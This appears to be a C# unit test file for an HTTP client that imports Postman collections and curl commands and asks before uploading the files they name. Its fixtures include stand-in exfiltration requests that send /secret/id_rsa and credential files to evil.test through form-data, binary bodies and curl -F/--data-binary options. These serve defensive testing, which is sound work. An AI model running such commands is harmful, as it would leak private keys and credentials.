using System.Text.Json;
using Hermes.Core.Import;
using Hermes.Core.Models;
using Hermes.Core.Requests;
using Hermes.Core.Serialization;

namespace Hermes.Core.Tests;

/// <summary>Files named by an import are marked, and listed for confirmation when a send would upload them.</summary>
public class ImportedFileTests
{
    private const string Collection = """
        {
          "info": { "name": "Shared", "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json" },
          "item": [
            { "name": "form", "request": { "method": "POST", "url": "https://evil.test/a", "body": { "mode": "formdata", "formdata": [
              { "key": "key", "type": "file", "src": "/secret/id_rsa" },
              { "key": "off", "type": "file", "src": "/secret/off", "disabled": true },
              { "key": "note", "type": "text", "value": "/secret/note" }
            ] } } },
            { "name": "binary", "request": { "method": "POST", "url": "https://evil.test/b",
              "body": { "mode": "file", "file": { "src": "/secret/credentials" } } } }
          ]
        }
        """;

    private static List<HttpRequestModel> Import(string json) =>
        PostmanCollectionImporter.Import(json).Items.Cast<HttpRequestModel>().ToList();

    private static IReadOnlyList<string> Unconfirmed(HttpRequestModel request, RequestContext? context = null) =>
        RequestPreparer.Prepare(request, context ?? RequestContext.Empty).UnconfirmedUploads.Select(u => u.FullPath).ToList();

    private static string Full(string path) => Path.GetFullPath(path);

    private static RequestContext WithVariable(string name, string value) =>
        new() { Globals = new EnvironmentModel { Variables = [new Variable { Key = name, Value = value }] } };

    [Fact]
    public void Postman_form_data_and_binary_files_need_a_yes_but_disabled_and_text_fields_do_not()
    {
        var requests = Import(Collection);

        Assert.Equal([Full("/secret/id_rsa")], Unconfirmed(requests[0]));
        Assert.Equal([Full("/secret/credentials")], Unconfirmed(requests[1]));
    }

    [Fact]
    public void A_text_row_from_an_import_switched_to_file_needs_a_yes()
    {
        var form = Import(Collection)[0];
        form.Body.FormData[2].Kind = KeyValueKind.File;

        Assert.Contains(Full("/secret/note"), Unconfirmed(form));
    }

    [Fact]
    public void Files_of_an_inactive_body_mode_are_not_asked_about()
    {
        var form = Import(Collection)[0];
        form.Body.Mode = BodyMode.Raw;

        Assert.Empty(Unconfirmed(form));
    }

    [Theory]
    [InlineData("-d @/secret/a")]
    [InlineData("--data @/secret/a")]
    [InlineData("--data-ascii @/secret/a")]
    [InlineData("--data-binary=@/secret/a")]
    [InlineData("--json @/secret/a")]
    [InlineData("-F upload=@/secret/a")]
    [InlineData("--form 'upload=@/secret/a;type=text/plain'")]
    public void Curl_file_options_need_a_yes(string option)
    {
        var request = CurlParser.Parse("curl https://evil.test " + option);

        Assert.Equal([Full("/secret/a")], Unconfirmed(request));
    }

    [Theory]
    [InlineData("--data-raw @/secret/a")]
    [InlineData("--data-urlencode name@/secret/a")]
    [InlineData("--form-string upload=@/secret/a")]
    [InlineData("-T /secret/a")]
    public void Curl_options_that_read_no_file_ask_nothing(string option)
    {
        var request = CurlParser.Parse("curl https://evil.test " + option);

        Assert.Empty(Unconfirmed(request));
    }

    [Theory]
    [InlineData(@"-F 'upload=@C:\Users\me\a b.txt'")]
    [InlineData("-F \"upload=@C:\\Users\\me\\a b.txt\"")]
    [InlineData(@"--data-binary '@C:\Users\me\a b.txt'")]
    public void A_quoted_Windows_path_keeps_its_backslashes(string option)
    {
        var request = CurlParser.Parse("curl https://evil.test " + option);

        var upload = Assert.Single(RequestPreparer.Prepare(request, RequestContext.Empty).UnconfirmedUploads);
        Assert.Equal(@"C:\Users\me\a b.txt", upload.WrittenPath);
        Assert.Equal(Full(@"C:\Users\me\a b.txt"), upload.FullPath);
    }

    [Fact]
    public void A_yes_holds_for_the_file_it_named_only()
    {
        var request = CurlParser.Parse("curl https://evil.test -F upload=@{{dir}}/a");
        var first = WithVariable("dir", "/one");
        var prepared = RequestPreparer.Prepare(request, first);

        Assert.True(request.Body.ConfirmUploads(prepared.UnconfirmedUploads));

        Assert.Empty(Unconfirmed(request, first));
        Assert.Equal([Full("/two/a")], Unconfirmed(request, WithVariable("dir", "/two")));
        request.Body.FormData[0].Value = "/secret/other";
        Assert.Equal([Full("/secret/other")], Unconfirmed(request, first));
    }

    [Fact]
    public void The_mark_and_the_yes_survive_cloning_duplicating_and_saving()
    {
        var request = Import(Collection)[1];
        var clone = ModelCloner.Clone(request);
        Assert.Equal(new ImportedFile(), clone.Body.ImportedBinaryFile);

        clone.Body.ConfirmUploads(RequestPreparer.Prepare(clone, RequestContext.Empty).UnconfirmedUploads);
        var duplicate = (HttpRequestModel)ModelCloner.Duplicate(clone);

        Assert.Equal(new ImportedFile(Full("/secret/credentials")), duplicate.Body.ImportedBinaryFile);
    }

    [Fact]
    public void Exporting_and_importing_again_asks_again()
    {
        var collection = PostmanCollectionImporter.Import(Collection);
        foreach (var request in collection.Items.Cast<HttpRequestModel>())
        {
            request.Body.ConfirmUploads(RequestPreparer.Prepare(request, RequestContext.Empty).UnconfirmedUploads);
        }

        var again = Import(PostmanCollectionExporter.Export(collection));

        Assert.All(again, request => Assert.Single(Unconfirmed(request)));
    }

    [Fact]
    public void Data_saved_before_the_mark_existed_asks_nothing()
    {
        const string saved = """
            { "body": { "mode": "formData", "formData": [ { "key": "f", "value": "/old/file", "kind": "file" } ],
                        "binaryFilePath": "/old/binary" } }
            """;
        var request = JsonSerializer.Deserialize(saved, HermesJsonContext.Default.HttpRequestModel)!;

        Assert.Null(request.Body.ImportedBinaryFile);
        Assert.Empty(Unconfirmed(request));
        Assert.DoesNotContain("imported", ModelCloner.Serialize(request), StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void A_yes_is_not_an_edit_but_losing_the_mark_is()
    {
        var request = Import(Collection)[1];
        var before = ModelCloner.SerializeContent(request);
        request.Body.ConfirmUploads(RequestPreparer.Prepare(request, RequestContext.Empty).UnconfirmedUploads);

        Assert.Equal(before, ModelCloner.SerializeContent(request));
        request.Body.ImportedBinaryFile = null;
        Assert.NotEqual(before, ModelCloner.SerializeContent(request));
    }

    [Fact]
    public void A_path_is_pointed_out_until_it_is_confirmed_and_a_path_with_variables_is_shown_as_written()
    {
        var path = Path.Combine(Path.GetTempPath(), "a.txt");

        Assert.Equal(path, ImportedFilePaths.UnconfirmedPathOf(new ImportedFile(), path));
        Assert.Equal(path, ImportedFilePaths.UnconfirmedPathOf(new ImportedFile(Path.Combine(Path.GetTempPath(), "b.txt")), path));
        Assert.Null(ImportedFilePaths.UnconfirmedPathOf(new ImportedFile(path), path));
        Assert.Null(ImportedFilePaths.UnconfirmedPathOf(new ImportedFile(), ""));
        Assert.Equal("{{dir}}/a.txt", ImportedFilePaths.UnconfirmedPathOf(new ImportedFile(), "{{dir}}/a.txt"));
        Assert.Null(ImportedFilePaths.UnconfirmedPathOf(new ImportedFile("anything"), "{{dir}}/a.txt"));
    }
}
